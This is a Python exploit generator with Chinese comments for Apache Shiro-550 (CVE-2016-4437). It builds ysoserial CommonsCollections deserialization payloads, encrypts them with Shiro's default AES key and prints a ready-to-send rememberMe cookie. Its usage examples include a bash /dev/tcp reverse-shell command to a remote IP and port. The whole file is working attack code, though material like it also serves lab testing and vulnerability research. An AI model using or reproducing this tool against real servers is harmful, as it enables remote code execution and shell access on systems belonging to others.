#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Shiro-550 CC1/CC3 一键 Payload 生成器
自动调用 YSOSerial 生成并加密

用法:
    python generate_cc1_payload.py
    
或直接生成:
    python generate_cc1_payload.py --chain CommonsCollections1 --cmd "calc.exe"
"""

import os
import sys
import base64
import subprocess
import argparse
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

# Shiro 1.2.4 默认密钥
DEFAULT_KEY = "kPH+bIxk5D2deZiIxcaaaA=="
YSOSERIAL_JAR = "ysoserial-all.jar"


def check_ysoserial():
    """检查 ysoserial 是否存在"""
    if not os.path.exists(YSOSERIAL_JAR):
        print(f"[-] 错误: 找不到 {YSOSERIAL_JAR}")
        print("[*] 请从以下地址下载:")
        print("    https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar")
        print(f"[*] 并放在当前目录: {os.getcwd()}")
        sys.exit(1)


def generate_payload(chain, command):
    """使用 YSOSerial 生成 payload"""
    check_ysoserial()
    
    cmd = ['java', '-jar', YSOSERIAL_JAR, chain, command]
    print(f"[*] 执行: {' '.join(cmd)}")
    
    result = subprocess.run(cmd, capture_output=True)
    
    if result.returncode != 0:
        print(f"[-] YSOSerial 错误: {result.stderr.decode('utf-8', errors='ignore')}")
        sys.exit(1)
    
    payload = result.stdout
    print(f"[+] Payload 生成成功: {len(payload)} 字节")
    return payload


def encrypt_payload(payload, key_base64):
    """AES-CBC 加密"""
    key = base64.b64decode(key_base64)
    iv = os.urandom(16)
    
    # PKCS7 填充
    padded = pad(payload, AES.block_size)
    
    # 加密
    cipher = AES.new(key, AES.MODE_CBC, iv)
    encrypted = cipher.encrypt(padded)
    
    # Base64(IV + Ciphertext)
    return base64.b64encode(iv + encrypted).decode('utf-8')


def main():
    parser = argparse.ArgumentParser(
        description='Shiro-550 CC1/CC3 一键 Payload 生成器',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
示例:
  # 生成 CC1 payload (默认)
  python %(prog)s
  
  # 生成 CC3 payload
  python %(prog)s --chain CommonsCollections3 --cmd "calc.exe"
  
  # Linux 反弹 shell
  python %(prog)s --cmd "bash -c 'exec bash -i &>/dev/tcp/10.10.10.10/4444 <&1'"
        '''
    )
    
    parser.add_argument('--chain', default='CommonsCollections1',
                       choices=['CommonsCollections1', 'CommonsCollections3', 
                                'CommonsCollections5', 'CommonsCollections6'],
                       help='使用链类型 (默认: CommonsCollections1)')
    parser.add_argument('--cmd', default='calc.exe',
                       help='要执行的命令 (默认: calc.exe)')
    parser.add_argument('--key', default=DEFAULT_KEY,
                       help=f'加密密钥 (默认: {DEFAULT_KEY})')
    parser.add_argument('-o', '--output',
                       help='输出文件')
    
    args = parser.parse_args()
    
    # Banner
    print("=" * 70)
    print("     Shiro-550 (CVE-2016-4437) CC1/CC3 Payload 生成器")
    print("=" * 70)
    print(f"[*] 利用链: {args.chain}")
    print(f"[*] 命令: {args.cmd}")
    print(f"[*] 密钥: {args.key}")
    
    # 生成 payload
    print("")
    payload = generate_payload(args.chain, args.cmd)
    
    # 加密
    print("")
    encrypted = encrypt_payload(payload, args.key)
    print(f"[+] 加密完成，Cookie 长度: {len(encrypted)}")
    
    # 输出结果
    print("")
    print("=" * 70)
    print("[+] 生成的 Cookie (完整复制到 Burp):")
    print("=" * 70)
    print(f"rememberMe={encrypted}")
    print("=" * 70)
    
    # 保存到文件
    if args.output:
        with open(args.output, 'w') as f:
            f.write(f"rememberMe={encrypted}")
        print(f"\n[+] 已保存到: {args.output}")
    
    # 提供测试方式
    print("")
    print("[*] 在 Burp Suite 中使用:")
    print("    1. 拦截任意请求到目标")
    print("    2. 添加 Header: Cookie: rememberMe=<上面的值>")
    print("    3. 发送即可看到计算器弹出")
    print("")
    print("[*] 或使用 curl 测试:")
    print(f"    curl http://localhost:8080/ -H \"Cookie: rememberMe={encrypted[:50]}...\"")


if __name__ == '__main__':
    main()
